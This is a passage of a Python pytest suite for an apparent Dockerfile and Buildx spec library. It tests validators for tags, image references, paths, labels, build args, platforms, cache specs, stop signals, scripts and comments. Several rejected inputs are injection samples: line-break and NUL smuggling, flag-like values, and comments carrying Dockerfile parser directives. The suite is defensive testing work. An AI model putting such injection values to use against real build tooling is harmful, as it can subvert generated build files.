        pytest.param("v\u00e9", "Invalid tag", id="non-ascii"),
        pytest.param("a" * 129, "Invalid tag", id="over-max-length"),
    ],
)
def test_image_tag_rejects_values_outside_the_oci_grammar(tag: Any, match: str) -> None:
    with pytest.raises(SpecValidationError, match=match):
        validate_image_tag(tag)


@pytest.mark.parametrize(
    "value",
    [
        pytest.param(None, id="none"),
        pytest.param("latest", id="bare-string"),
        *rejected_sequence_shapes(),
    ],
)
def test_image_tags_rejects_non_sequence_containers(value: Any) -> None:
    with pytest.raises(TypeError, match="must be a sequence"):
        validate_image_tags(value)


def test_image_tags_validates_deduplicates_and_keeps_caller_order() -> None:
    assert validate_image_tags(["latest", "Latest", "latest", "ci-scan"]) == (
        "latest",
        "Latest",
        "ci-scan",
    )


def test_image_tags_rejects_an_invalid_entry_with_its_field() -> None:
    with pytest.raises(SpecValidationError, match="extra_tags entry"):
        validate_image_tags(["latest", "not a tag"])


def test_image_tags_isolates_the_caller_sequence() -> None:
    source = ["latest"]

    validated = validate_image_tags(source)
    source.append("ci-scan")

    assert validated == ("latest",)


@pytest.mark.parametrize(
    "ref",
    [
        pytest.param("myapp:latest", id="single-component"),
        pytest.param("ghcr.io/acme/app:v1", id="registry-domain"),
        pytest.param("localhost:5000/acme/app:1.2.3", id="registry-port"),
        pytest.param("localhost:5000", id="name-and-tag-without-path"),
    ],
)
def test_tagged_image_ref_accepts_an_explicitly_tagged_repository(ref: str) -> None:
    assert validate_tagged_image_ref(ref) == ref


@pytest.mark.parametrize(
    ("ref", "match"),
    [
        pytest.param(None, "must be a str", id="none"),
        pytest.param(123, "must be a str", id="int"),
        pytest.param("ghcr.io/acme/app", "explicit ':tag'", id="untagged-repository"),
        pytest.param(
            "registry.example.com:5000/app", "Invalid image reference tag", id="untagged-port"
        ),
        pytest.param(
            "ghcr.io/acme/app@sha256:" + "a" * 64,
            "not a digest reference",
            id="digest-only",
        ),
        pytest.param(
            "ghcr.io/acme/app:v1@sha256:" + "a" * 64,
            "not a digest reference",
            id="tag-and-digest",
        ),
        pytest.param(
            "ghcr.io/Acme/app:v1", "Invalid image reference repository", id="uppercase-path"
        ),
        pytest.param("ghcr.io/acme/app:", "Invalid image reference tag", id="empty-tag"),
        pytest.param("ghcr.io/acme/app:-v1", "Invalid image reference tag", id="flag-like-tag"),
        pytest.param("ghcr.io/acme/app:v 1", "Invalid image reference tag", id="space-in-tag"),
    ],
)
def test_tagged_image_ref_rejects_untagged_digest_and_malformed_refs(ref: Any, match: str) -> None:
    with pytest.raises(SpecValidationError, match=match):
        validate_tagged_image_ref(ref)


@pytest.mark.parametrize(
    "value",
    [
        pytest.param(None, id="none"),
        pytest.param("myapp:latest", id="bare-string"),
        *rejected_sequence_shapes(),
    ],
)
def test_tagged_image_refs_rejects_non_sequence_containers(value: Any) -> None:
    with pytest.raises(TypeError, match="must be a sequence of tagged image references"):
        validate_tagged_image_refs(value)


def test_tagged_image_refs_validates_deduplicates_and_keeps_caller_order() -> None:
    assert validate_tagged_image_refs(
        ["ghcr.io/acme/app:v1", "ghcr.io/acme/app:V1", "ghcr.io/acme/app:v1", "myapp:latest"]
    ) == ("ghcr.io/acme/app:v1", "ghcr.io/acme/app:V1", "myapp:latest")


@pytest.mark.parametrize(
    ("ref", "match"),
    [
        pytest.param("ghcr.io/acme/app", "explicit ':tag'", id="untagged"),
        pytest.param(
            "ghcr.io/acme/app@sha256:" + "a" * 64,
            "not a digest reference",
            id="digest",
        ),
        pytest.param("ghcr.io/acme/app:v 1", "Invalid extra_tags entry tag", id="invalid-tag"),
        pytest.param(123, "must be a str", id="non-string"),
    ],
)
def test_tagged_image_refs_rejects_an_invalid_entry_with_its_field(ref: Any, match: str) -> None:
    with pytest.raises(SpecValidationError, match=match):
        validate_tagged_image_refs(["myapp:latest", ref])


def test_tagged_image_refs_accepts_an_empty_sequence() -> None:
    assert validate_tagged_image_refs([]) == ()


def test_tagged_image_refs_isolates_the_caller_sequence() -> None:
    source = ["myapp:latest"]

    validated = validate_tagged_image_refs(source)
    source.append("myapp:dev")

    assert validated == ("myapp:latest",)


@pytest.mark.parametrize(
    "path",
    [
        pytest.param("rootfs.ext4", id="bare-name"),
        pytest.param("/var/lib/containerspec/rootfs.ext4", id="absolute"),
        pytest.param("dir/image.tar", id="relative"),
    ],
)
def test_artifact_path_accepts_artifact_file_paths(path: str) -> None:
    assert validate_artifact_path(path) == path


@pytest.mark.parametrize(
    ("path", "match"),
    [
        pytest.param(None, "must be a str", id="none"),
        pytest.param(123, "must be a str", id="int"),
        pytest.param(b"rootfs", "must be a str", id="bytes"),
        pytest.param("", "empty or whitespace-only", id="empty"),
        pytest.param("   ", "empty or whitespace-only", id="whitespace"),
        pytest.param("/", "not a directory", id="root"),
        pytest.param(".", "not a directory", id="dot"),
        pytest.param("..", "not a directory", id="dot-dot"),
        pytest.param("dir/..", "not a directory", id="dot-dot-component"),
        pytest.param("out/rootfs.ext4/", "not a directory", id="trailing-slash"),
        pytest.param("out/rootfs.ext4/.", "not a directory", id="trailing-dot"),
        pytest.param("dir/", "not a directory", id="trailing-dir"),
        pytest.param("a\x00b", "NUL, CR, and LF", id="nul"),
        pytest.param("a\rb", "NUL, CR, and LF", id="carriage-return"),
        pytest.param("a\nb", "NUL, CR, and LF", id="newline"),
    ],
)
def test_artifact_path_rejects_directory_only_or_control_character_paths(
    path: Any, match: str
) -> None:
    with pytest.raises(ValueError, match=match):
        validate_artifact_path(path)


class TestSpecValidationErrorContract:
    def test_is_a_value_error_subclass_for_existing_callers(self) -> None:
        assert issubclass(SpecValidationError, ValueError)

    @pytest.mark.parametrize(
        ("validate", "value"),
        [
            pytest.param(validate_name, "bad value", id="name"),
            pytest.param(validate_version, "bad value", id="version"),
            pytest.param(validate_path, "bad value", id="path"),
            pytest.param(validate_directive_value, "trailing \\", id="directive-value"),
        ],
    )
    def test_validators_raise_the_caller_facing_subtype(
        self, validate: Callable[..., str], value: str
    ) -> None:
        with pytest.raises(SpecValidationError):
            validate(value, field="field")

    def test_container_shape_errors_stay_type_errors(self) -> None:
        with pytest.raises(TypeError):
            validate_build_args(["A=1"])


_RESERVED_LABEL_KEYS = [
    pytest.param("containerspec", id="bare"),
    pytest.param("containerspec.image_spec", id="dotted"),
    pytest.param("containerspec-extra", id="dashed"),
    pytest.param("containerspecfoo", id="suffixed"),
    pytest.param("CONTAINERSPEC_X", id="uppercase"),
    pytest.param("ContainerSpec", id="mixed-case"),
]


@pytest.mark.parametrize("key", _RESERVED_LABEL_KEYS)
def test_label_key_rejects_the_whole_reserved_containerspec_namespace(key: str) -> None:
    with pytest.raises(SpecValidationError, match="label namespace is reserved"):
        validate_label_key(key)


@pytest.mark.parametrize(
    "key",
    [
        pytest.param("org.example.version", id="reverse-dns"),
        pytest.param("io.kubernetes.pod.name", id="kubernetes"),
        pytest.param("app", id="single-component"),
        pytest.param("a", id="single-character"),
    ],
)
def test_label_key_accepts_unreserved_keys_verbatim(key: str) -> None:
    assert validate_label_key(key) == key


def test_label_mapping_returns_an_empty_mapping_only_when_allowed() -> None:
    assert validate_label_mapping({}, allow_empty=True) == {}
    with pytest.raises(SpecValidationError, match="at least one key-value pair"):
        validate_label_mapping({})


def test_label_mapping_sorts_keys_and_rejects_reserved_keys() -> None:
    assert validate_label_mapping({"b": "2", "a": "1"}, allow_empty=True) == {
        "a": "1",
        "b": "2",
    }
    with pytest.raises(SpecValidationError, match="label namespace is reserved"):
        validate_label_mapping({"containerspec.other": "x"})


def test_build_args_normalize_absent_and_empty_mappings_to_none() -> None:
    assert validate_build_args(None) is None
    assert validate_build_args({}) is None


def test_build_args_sort_keys_without_mutating_the_caller_mapping() -> None:
    caller = {"B": "2", "A": "1"}

    assert validate_build_args(caller) == {"A": "1", "B": "2"}
    assert caller == {"B": "2", "A": "1"}


@pytest.mark.parametrize(
    "value",
    [
        pytest.param("", id="empty"),
        pytest.param(" ", id="space"),
        pytest.param("\t", id="tab"),
        pytest.param('a "quoted" value', id="quotes"),
        pytest.param("$HOME", id="dollar"),
        pytest.param("trailing\\", id="trailing-backslash"),
    ],
)
def test_build_args_accept_values_argv_can_carry_verbatim(value: str) -> None:
    assert validate_build_args({"KEY": value}) == {"KEY": value}


def test_build_args_neutralize_lone_surrogates_before_hashing() -> None:
    assert validate_build_args({"KEY": "a\ud800b"}) == {"KEY": "a\ufffdb"}


@pytest.mark.parametrize(
    "bad",
    [
        pytest.param("A=1", id="str"),
        pytest.param([("A", "1")], id="list"),
        pytest.param(1, id="int"),
    ],
)
def test_build_args_reject_non_mapping_containers(bad: object) -> None:
    with pytest.raises(TypeError, match="build_args must be a mapping"):
        validate_build_args(bad)


@pytest.mark.parametrize(
    "key",
    [
        pytest.param("1BAD", id="leading-digit"),
        pytest.param("BAD-KEY", id="dash"),
        pytest.param("", id="empty"),
        pytest.param(None, id="none"),
    ],
)
def test_build_args_reject_invalid_env_keys(key: object) -> None:
    with pytest.raises(SpecValidationError, match="build arg name"):
        validate_build_args({key: "value"})


def test_build_args_reject_non_str_values_without_echoing_them() -> None:
    with pytest.raises(SpecValidationError, match="value must be a str") as exc_info:
        validate_build_args({"TOKEN": 12345})

    assert "12345" not in str(exc_info.value)


@pytest.mark.parametrize(
    "char",
    [pytest.param("\x00", id="nul"), pytest.param("\r", id="cr"), pytest.param("\n", id="lf")],
)
def test_build_args_reject_line_breaks_without_echoing_the_value(char: str) -> None:
    with pytest.raises(SpecValidationError, match="NUL, CR, or LF") as exc_info:
        validate_build_args({"TOKEN": f"s3cr3t{char}value"})

    assert "s3cr3t" not in str(exc_info.value)


_VALID_PLATFORMS = [
    pytest.param("linux/amd64", id="amd64"),
    pytest.param("linux/arm64", id="arm64"),
    pytest.param("linux/arm64/v8", id="arm64-v8"),
    pytest.param("linux/arm/v7", id="arm-v7"),
    pytest.param("linux/arm64/v8.1", id="dotted-variant"),
    pytest.param("linux/386", id="numeric-arch"),
    pytest.param("linux/ppc64le", id="ppc64le"),
    pytest.param("windows/amd64", id="windows"),
    pytest.param("darwin/arm64", id="darwin"),
    pytest.param("wasi/wasm", id="wasi"),
]


@pytest.mark.parametrize("platform", _VALID_PLATFORMS)
def test_platform_accepts_os_arch_and_optional_variant_verbatim(platform: str) -> None:
    assert validate_platform(platform) == platform


@pytest.mark.parametrize(
    "platform",
    [
        pytest.param("linux", id="os-only"),
        pytest.param("local", id="single-component"),
        pytest.param("386/linux", id="swapped"),
        pytest.param("Linux/amd64", id="uppercase-os"),
        pytest.param("linux/AMD64", id="uppercase-arch"),
        pytest.param("linux/amd64,linux/arm64", id="comma-list"),
        pytest.param("linux/amd64 ", id="trailing-space"),
        pytest.param(" linux/amd64", id="leading-space"),
        pytest.param("linux/", id="missing-arch"),
        pytest.param("/amd64", id="missing-os"),
        pytest.param("linux/amd64/v8/x", id="four-segments"),
        pytest.param("linux/arm64/..", id="dot-dot"),
        pytest.param("linux/arm64/v1..2", id="embedded-dot-dot"),
        pytest.param("linux/amd64\n", id="trailing-newline"),
        pytest.param("", id="empty"),
        pytest.param(None, id="none"),
        pytest.param(123, id="int"),
    ],
)
def test_platform_rejects_values_that_cannot_be_one_platform(platform: object) -> None:
    with pytest.raises(SpecValidationError, match="platform"):
        validate_platform(platform)


@pytest.mark.parametrize(
    "entry",
    [
        pytest.param("ghcr.io/acme/app:cache", id="shorthand-registry-ref"),
        pytest.param("type=local,dest=/tmp/cache", id="typed-local"),
        pytest.param("type=registry,ref=ghcr.io/acme/app:cache", id="typed-registry"),
        pytest.param("type=gha,url=https://gha.example,scope=build", id="typed-gha"),
        pytest.param(
            'type=s3,"bucket=acme,private","secret_access_key=s3cr3t,with,commas"',
            id="quoted-csv-fields",
        ),
        pytest.param("TYPE=local,dest=/tmp/cache", id="uppercase-option-key"),
        pytest.param("type=future_backend,option=value", id="open-future-backend"),
    ],
)
def test_buildx_cache_spec_accepts_supported_entries_verbatim(entry: str) -> None:
    assert validate_buildx_cache_spec(entry, field="cache_from[0]") == entry


@pytest.mark.parametrize(
    "entry",
    [
        pytest.param(None, id="none"),
        pytest.param(123, id="int"),
        pytest.param(b"type=local", id="bytes"),
        pytest.param("", id="empty"),
        pytest.param("   ", id="whitespace"),
        pytest.param(" type=local", id="leading-space"),
        pytest.param("type=local ", id="trailing-space"),
        pytest.param("-type=local", id="leading-dash"),
        pytest.param("type=local\ndest=/tmp", id="newline"),
        pytest.param("type=local\x00", id="nul"),
        pytest.param("type=local\ud800", id="lone-surrogate"),
        pytest.param('type=local,"dest=/tmp/a', id="unclosed-quote"),
        pytest.param("type=local,dest", id="field-without-value"),
        pytest.param("type=local,,dest=/tmp", id="empty-field"),
        pytest.param("type=local,=x", id="empty-key"),
        pytest.param("type=local,bad key=x", id="invalid-key-character"),
        pytest.param("type=local,type=registry", id="duplicate-key"),
        pytest.param("type=local,TYPE=registry", id="duplicate-key-case"),
        pytest.param("dest=/tmp/cache", id="missing-type"),
        pytest.param("type=", id="empty-type"),
        pytest.param("type=Local", id="uppercase-type"),
    ],
)
def test_buildx_cache_spec_rejects_structural_failures(entry: object) -> None:
    with pytest.raises(SpecValidationError, match="cache_from"):
        validate_buildx_cache_spec(entry, field="cache_from[0]")


def test_buildx_cache_spec_errors_never_echo_the_entry() -> None:
    secret = "s3cr3t-token"
    entries = [
        f'type=local,"dest=/tmp/{secret}',
        f"type=gha,TOKEN={secret},TOKEN=again",
        f"ghcr.io/acme/app:cache {secret}",
        f"ghcr.io/acme/app@sha256:{secret}",
    ]

    for entry in entries:
        with pytest.raises(SpecValidationError) as exc_info:
            validate_buildx_cache_spec(entry, field="cache_to[0]")

        assert secret not in str(exc_info.value)


@pytest.mark.parametrize(
    ("signal", "expected"),
    [
        pytest.param("SIGTERM", "SIGTERM", id="sig-prefixed"),
        pytest.param("term", "SIGTERM", id="lowercase"),
        pytest.param("SigQuit", "SIGQUIT", id="mixed-case"),
        pytest.param("KILL", "SIGKILL", id="name-without-prefix"),
        pytest.param("IOT", "SIGIOT", id="alias-iot"),
        pytest.param("RTMIN", "SIGRTMIN", id="realtime-min"),
        pytest.param("RTMIN+1", "SIGRTMIN+1", id="realtime-min-plus-one"),
        pytest.param("RTMIN+15", "SIGRTMIN+15", id="realtime-min-plus-max"),
        pytest.param("RTMAX-14", "SIGRTMAX-14", id="realtime-max-minus-max"),
        pytest.param("RTMAX-1", "SIGRTMAX-1", id="realtime-max-minus-one"),
        pytest.param("RTMAX", "SIGRTMAX", id="realtime-max"),
        pytest.param(1, "1", id="int-min"),
        pytest.param(64, "64", id="int-max"),
        pytest.param("9", "9", id="numeric-string"),
        pytest.param("64", "64", id="numeric-string-max"),
    ],
)
def test_stopsignal_canonicalizes_names_and_numbers(signal: object, expected: str) -> None:
    assert validate_stopsignal(signal) == expected


@pytest.mark.parametrize(
    "signal",
    [
        pytest.param(True, id="bool-true"),
        pytest.param(False, id="bool-false"),
        pytest.param(0, id="int-zero"),
        pytest.param(65, id="int-too-high"),
        pytest.param(-1, id="int-negative"),
        pytest.param(9.0, id="float"),
        pytest.param("0", id="zero-string"),
        pytest.param("00", id="double-zero"),
        pytest.param("09", id="leading-zero"),
        pytest.param("+9", id="plus-sign"),
        pytest.param("-1", id="minus-sign"),
        pytest.param("65", id="numeric-too-high"),
        pytest.param(" 9", id="leading-space"),
        pytest.param("9 ", id="trailing-space"),
        pytest.param("\t9", id="tab"),
        pytest.param("\u0669", id="arabic-indic-nine"),
        pytest.param("\uff19", id="fullwidth-nine"),
        pytest.param("SIG", id="sig-alone"),
        pytest.param("SIGSIGTERM", id="double-prefix"),
        pytest.param("RTMIN+0", id="realtime-min-plus-zero"),
        pytest.param("RTMIN+16", id="realtime-min-overflow"),
        pytest.param("RTMAX-15", id="realtime-max-underrun"),
        pytest.param("UNUSED", id="duplicate-sys-alias"),
        pytest.param("$VAR", id="variable"),
        pytest.param("SIG TERM", id="inner-space"),
        pytest.param("SIGTERM\n", id="trailing-newline"),
        pytest.param("SIGTERM\x00", id="nul"),
        pytest.param("", id="empty"),
        pytest.param(None, id="none"),
        pytest.param([9], id="list"),
    ],
)
def test_stopsignal_rejects_values_outside_the_signal_contract(signal: object) -> None:
    with pytest.raises(SpecValidationError, match="stopsignal"):
        validate_stopsignal(signal)


def test_stopsignal_never_cross_maps_names_and_numbers() -> None:
    assert validate_stopsignal(9) == "9"
    assert validate_stopsignal("9") == "9"
    assert validate_stopsignal("KILL") == "SIGKILL"
    assert validate_stopsignal(9) != validate_stopsignal("KILL")


def test_stopsignal_accepts_every_name_in_the_linux_signal_table() -> None:
    standard_names = (
        "ABRT",
        "ALRM",
        "BUS",
        "CHLD",
        "CLD",
        "CONT",
        "FPE",
        "HUP",
        "ILL",
        "INT",
        "IO",
        "IOT",
        "KILL",
        "PIPE",
        "POLL",
        "PROF",
        "PWR",
        "QUIT",
        "SEGV",
        "STKFLT",
        "STOP",
        "SYS",
        "TERM",
        "TRAP",
        "TSTP",
        "TTIN",
        "TTOU",
        "URG",
        "USR1",
        "USR2",
        "VTALRM",
        "WINCH",
        "XCPU",
        "XFSZ",
    )
    realtime_names = (
        "RTMIN",
        *(f"RTMIN+{offset}" for offset in range(1, 16)),
        *(f"RTMAX-{offset}" for offset in range(14, 0, -1)),
        "RTMAX",
    )
    names = (*standard_names, *realtime_names)

    assert len(names) == 65
    for name in names:
        assert validate_stopsignal(name) == f"SIG{name}", name


@pytest.mark.parametrize(
    "signal",
    [pytest.param("9" * 5000, id="numeric-string"), pytest.param(10**5000, id="integer")],
)
def test_stopsignal_rejects_oversized_numbers_with_the_public_error(signal: object) -> None:
    with pytest.raises(SpecValidationError, match="stopsignal"):
        validate_stopsignal(signal)


@pytest.mark.parametrize(
    "commands",
    [
        pytest.param(["/bin/bash", "-euo", "pipefail", "-c"], id="list"),
        pytest.param(("/bin/sh", "-c"), id="tuple"),
        pytest.param(["/bin/false"], id="single-command"),
        pytest.param(["cmd.exe", "/S", "/C"], id="windows-shell"),
        pytest.param(["/usr/bin/env", "bash", "-c"], id="shebang-style"),
    ],
)
def test_shell_commands_accept_any_sequence_and_store_a_tuple(commands: object) -> None:
    assert validate_shell_commands(commands) == tuple(commands)  # type: ignore[arg-type]  # parametrized sequences


def test_shell_commands_preserve_argument_text_verbatim() -> None:
    commands = ["/bin/sh", "-c", 'printf "%s\\n" "a b" $LITERAL']
    assert validate_shell_commands(commands) == tuple(commands)


@pytest.mark.parametrize(
    "commands",
    [
        pytest.param(None, id="none"),
        pytest.param("/bin/sh", id="bare-string"),
        *rejected_sequence_shapes(),
        pytest.param(42, id="int"),
    ],
)
def test_shell_commands_reject_a_non_sequence_container(commands: object) -> None:
    with pytest.raises(TypeError, match="shell commands"):
        validate_shell_commands(commands)


@pytest.mark.parametrize(
    "commands",
    [
        pytest.param((), id="empty-tuple"),
        pytest.param([], id="empty-list"),
        pytest.param(("",), id="empty-executable"),
        pytest.param(("   ",), id="blank-executable"),
        pytest.param(("/bin/sh", 1), id="non-str-argument"),
        pytest.param(("/bin/sh", "\x00"), id="nul"),
        pytest.param(("/bin/sh", "\r"), id="carriage-return"),
        pytest.param(("/bin/sh", "\n"), id="newline"),
        pytest.param(("/bin/sh", "\x1b"), id="escape"),
        pytest.param(("/bin/sh", "\x85"), id="c1-control"),
        pytest.param(("/bin/sh", "\u2028"), id="line-separator"),
        pytest.param(("/bin/sh", "\u2029"), id="paragraph-separator"),
        pytest.param(("/bin/sh", "a\ud800b"), id="lone-surrogate"),
    ],
)
def test_shell_commands_reject_values_that_corrupt_the_directive(commands: object) -> None:
    with pytest.raises(SpecValidationError, match="shell"):
        validate_shell_commands(commands)


@pytest.mark.parametrize(
    ("script", "expected"),
    [
        pytest.param("echo hi", "echo hi\n", id="appends-the-missing-newline"),
        pytest.param("echo hi\n", "echo hi\n", id="keeps-one-trailing-newline"),
        pytest.param("echo hi\n\n", "echo hi\n\n", id="keeps-a-trailing-blank-line"),
        pytest.param("  indented\n\t\n", "  indented\n\t\n", id="preserves-indentation-and-tabs"),
        pytest.param("#!/bin/sh\necho hi\n", "#!/bin/sh\necho hi\n", id="preserves-a-shebang"),
    ],
)
def test_script_canonicalizes_only_the_trailing_newline(script: str, expected: str) -> None:
    assert validate_script(script) == expected


@pytest.mark.parametrize(
    "script",
    [
        pytest.param("", id="empty"),
        pytest.param("   ", id="spaces"),
        pytest.param("\n\t\n", id="whitespace-only"),
        pytest.param(42, id="int"),
        pytest.param(None, id="none"),
        pytest.param(b"echo hi", id="bytes"),
        pytest.param("echo hi\r\n", id="carriage-return"),
        pytest.param("echo\x00hi", id="nul"),
        pytest.param("echo\x1bhi", id="escape"),
        pytest.param("echo\x85hi", id="c1-control"),
        pytest.param("echo\u2028hi", id="line-separator"),
        pytest.param("echo\u2029hi", id="paragraph-separator"),
        pytest.param("echo \ud800 hi", id="lone-surrogate"),
    ],
)
def test_script_rejects_blank_and_heredoc_corrupting_values(script: object) -> None:
    with pytest.raises(SpecValidationError, match="run_script script"):
        validate_script(script)


@pytest.mark.parametrize(
    ("shell", "expected"),
    [
        pytest.param(None, None, id="none"),
        pytest.param("python3", ("python3",), id="named-executable"),
        pytest.param("/bin/bash", ("/bin/bash",), id="absolute-executable"),
        pytest.param(
            ["/bin/bash", "-euo", "pipefail"],
            ("/bin/bash", "-euo", "pipefail"),
            id="argv-with-flags",
        ),
        pytest.param(("python3", "-u"), ("python3", "-u"), id="tuple-argv"),
    ],
)
def test_run_script_shell_normalizes_to_an_optional_tuple(
    shell: object, expected: tuple[str, ...] | None
) -> None:
    assert validate_run_script_shell(shell) == expected


@pytest.mark.parametrize("shell", [*rejected_sequence_shapes(), pytest.param(42, id="int")])
def test_run_script_shell_rejects_non_sequence_containers(shell: object) -> None:
    with pytest.raises(TypeError, match="run_script shell"):
        validate_run_script_shell(shell)


@pytest.mark.parametrize(
    "shell",
    [
        pytest.param((), id="empty-tuple"),
        pytest.param([], id="empty-list"),
        pytest.param("", id="empty-executable"),
        pytest.param("  ", id="blank-executable"),
        pytest.param("/bin/sh -c", id="executable-with-a-space"),
        pytest.param(("/bin/bash", 1), id="non-str-argument"),
        pytest.param(("/bin/bash", "\x00"), id="nul"),
        pytest.param(("/bin/bash", "\n"), id="newline"),
        pytest.param(("/bin/bash", "\u2029"), id="paragraph-separator"),
        pytest.param(("/bin/bash", "a\ud800b"), id="lone-surrogate"),
    ],
)
def test_run_script_shell_rejects_values_that_corrupt_the_directive(shell: object) -> None:
    with pytest.raises(SpecValidationError, match="run_script shell"):
        validate_run_script_shell(shell)


@pytest.mark.parametrize(
    ("header", "expected"),
    [
        pytest.param(None, (), id="none"),
        pytest.param("DO NOT EDIT", ("# DO NOT EDIT",), id="single-line"),
        pytest.param(
            "DO NOT EDIT\nGenerated by containerspec",
            ("# DO NOT EDIT", "# Generated by containerspec"),
            id="multi-line-string",
        ),
        pytest.param(
            "DO NOT EDIT\n",
            ("# DO NOT EDIT",),
            id="trailing-newline-adds-no-blank-line",
        ),
        pytest.param("# Header\n## Section", ("# Header", "## Section"), id="already-commented"),
        pytest.param(
            "one\n \n#\n\t\n",
            ("# one", "#", "#", "#"),
            id="blank-lines-become-a-bare-hash",
        ),
        pytest.param("tab\tinside", ("# tab\tinside",), id="keeps-tabs"),
        pytest.param(
            ["owner: platform", "  ", "## note"],
            ("# owner: platform", "#", "## note"),
            id="sequence",
        ),
    ],
)
def test_dockerfile_header_normalizes_every_line_into_a_comment(
    header: object, expected: tuple[str, ...]
) -> None:
    assert validate_dockerfile_header(header) == expected


@pytest.mark.parametrize(
    ("comment", "expected"),
    [
        pytest.param("Why this step", ("# Why this step",), id="single-line"),
        pytest.param(
            "First reason\nSecond reason",
            ("# First reason", "# Second reason"),
            id="multi-line-string",
        ),
        pytest.param("Reason\n", ("# Reason",), id="trailing-newline-adds-no-blank-line"),
        pytest.param("# already a comment", ("# already a comment",), id="already-commented"),
        pytest.param(" \n#\n", ("#", "#"), id="blank-lines-become-a-bare-hash"),
        pytest.param(
            ["Runtime deps.", "Pinned by the lockfile."],
            ("# Runtime deps.", "# Pinned by the lockfile."),
            id="sequence",
        ),
    ],
)
def test_comment_normalizes_every_line_like_a_header(
    comment: object, expected: tuple[str, ...]
) -> None:
    assert validate_comment(comment) == expected


@pytest.mark.parametrize("comment", [*rejected_sequence_shapes(), pytest.param(42, id="int")])
def test_comment_rejects_non_sequence_containers(comment: object) -> None:
    with pytest.raises(TypeError, match="comment"):
        validate_comment(comment)


@pytest.mark.parametrize(
    "comment",
    [
        pytest.param(None, id="none"),
        pytest.param("", id="empty-string"),
        pytest.param("   ", id="whitespace-string"),
        pytest.param("\n\t\n", id="blank-lines-only"),
        pytest.param((), id="empty-tuple"),
        pytest.param([], id="empty-list"),
        pytest.param("syntax=docker/dockerfile:1.10", id="bare-syntax-directive"),
        pytest.param("# syntax=docker/dockerfile:1.10", id="commented-syntax-directive"),
        pytest.param("# escape=\\", id="escape-directive"),
        pytest.param("\u3000check=skip=all", id="ideographic-space-check-directive"),
        pytest.param(["first line", "syntax=x"], id="directive-in-a-later-sequence-element"),
        pytest.param(["first line", "two\nlines"], id="newline-inside-sequence-element"),
        pytest.param("a\x00b", id="nul"),
        pytest.param("a\rb", id="carriage-return"),
        pytest.param("a\u2028b", id="line-separator"),
        pytest.param("a\ud800b", id="lone-surrogate"),
        pytest.param(("ok", 42), id="non-str-line"),
    ],
)
def test_comment_rejects_values_that_cannot_stay_a_comment(comment: object) -> None:
    with pytest.raises(SpecValidationError, match="comment"):
        validate_comment(comment)


@pytest.mark.parametrize("header", [*rejected_sequence_shapes(), pytest.param(42, id="int")])
def test_dockerfile_header_rejects_non_sequence_containers(header: object) -> None:
    with pytest.raises(TypeError, match="header"):
        validate_dockerfile_header(header)


@pytest.mark.parametrize(
    "header",
    [
        pytest.param("", id="empty-string"),
        pytest.param("   ", id="whitespace-string"),
        pytest.param("\n\t\n", id="blank-lines-only"),
        pytest.param((), id="empty-tuple"),
        pytest.param([], id="empty-list"),
        pytest.param("syntax=docker/dockerfile:1.10", id="bare-syntax-directive"),
        pytest.param("# syntax=docker/dockerfile:1.10", id="commented-syntax-directive"),
        pytest.param("\t#  SYNTAX=x", id="whitespace-and-case"),
        pytest.param("# escape=\\", id="escape-directive"),
        pytest.param("check=skip=all", id="check-directive"),
        pytest.param("\u00a0syntax=docker/dockerfile:1.10", id="bare-nbsp-syntax-directive"),
        pytest.param("#\u00a0syntax=docker/dockerfile:1.10", id="commented-nbsp-syntax-directive"),
        pytest.param("#\u00a0escape=z", id="commented-nbsp-escape-directive"),
        pytest.param("\u2009escape=z", id="bare-thin-space-escape-directive"),
        pytest.param("#\u2009check=skip=all", id="commented-thin-space-check-directive"),
        pytest.param("\u3000syntax=docker/dockerfile:1.10", id="bare-ideographic-syntax-directive"),
        pytest.param("#\u3000escape\u3000=z", id="commented-ideographic-escape-directive"),
        pytest.param("\u3000check\u00a0=skip=all", id="bare-ideographic-check-directive"),
        pytest.param(["ok", "syntax=x"], id="directive-in-sequence"),
        pytest.param("a\x00b", id="nul"),
        pytest.param("a\rb", id="carriage-return"),
        pytest.param("a\x1bb", id="escape-control"),
        pytest.param("a\u2028b", id="line-separator"),
        pytest.param("a\ud800b", id="lone-surrogate"),
        pytest.param(("ok", "two\nlines"), id="newline-inside-sequence-element"),
        pytest.param(("ok", 42), id="non-str-line"),
    ],
)
def test_dockerfile_header_rejects_values_that_cannot_stay_a_comment(
    header: object,
) -> None:
    with pytest.raises(SpecValidationError, match="header"):
        validate_dockerfile_header(header)


@pytest.mark.parametrize(
    ("value", "expected"),
    [
        pytest.param(None, None, id="omit"),
        pytest.param(True, True, id="true"),
        pytest.param(False, False, id="false"),
        pytest.param("mode=max", "mode=max", id="single-attribute"),
        pytest.param(
            "mode=min,builder-id=https://builder.example",
            "mode=min,builder-id=https://builder.example",
            id="multiple-attributes",
        ),
        pytest.param(
            "SOURCE_DATE_EPOCH=1700000000", "SOURCE_DATE_EPOCH=1700000000", id="future-attribute"
        ),
        pytest.param(
            'mode=max,"builder-id=has,comma"', 'mode=max,"builder-id=has,comma"', id="quoted-field"
        ),
    ],
)
def test_buildx_attestation_accepts_booleans_and_structural_csv(
    value: object, expected: bool | str | None
) -> None:
    assert validate_buildx_attestation(value, field="provenance") == expected


@pytest.mark.parametrize(
    ("value", "match"),
    [
        pytest.param(0, "must be a bool", id="int-zero"),
        pytest.param(1, "must be a bool", id="int-one"),
        pytest.param(b"mode=max", "must be a bool", id="bytes"),
        pytest.param("", "cannot be empty", id="empty"),
        pytest.param("   ", "cannot be empty", id="whitespace"),
        pytest.param(" mode=max", "start or end with whitespace", id="leading-space"),
        pytest.param("mode=max ", "start or end with whitespace", id="trailing-space"),
        pytest.param("-mode=max", "start with '-'", id="flag-like"),
        pytest.param("mode=max\nbuilder-id=x", "control characters", id="newline"),
        pytest.param("mode=max\x00", "control characters", id="nul"),
        pytest.param("mode=max\u2028builder-id=x", "Unicode line separators", id="line-separator"),
        pytest.param("mode=max\ud800", "lone surrogates", id="lone-surrogate"),
        pytest.param("true", "Python bool", id="bare-true"),
        pytest.param("FALSE", "Python bool", id="bare-false"),
        pytest.param(
            'mode=max,"builder-id=x', "not a valid Buildx attestation", id="unclosed-quote"
        ),
        pytest.param(
            "mode=max,builder-id", "not a valid Buildx attestation", id="field-without-value"
        ),
        pytest.param("mode=max,,builder-id=x", "not a valid Buildx attestation", id="empty-field"),
        pytest.param("=max", "not a valid Buildx attestation", id="empty-key"),
        pytest.param("m\u00f6de=max", "ASCII key", id="non-ascii-key"),
        pytest.param("mode=", "needs a non-empty value", id="empty-attribute-value"),
        pytest.param("mode=max,mode=min", "duplicate attribute", id="duplicate-key"),
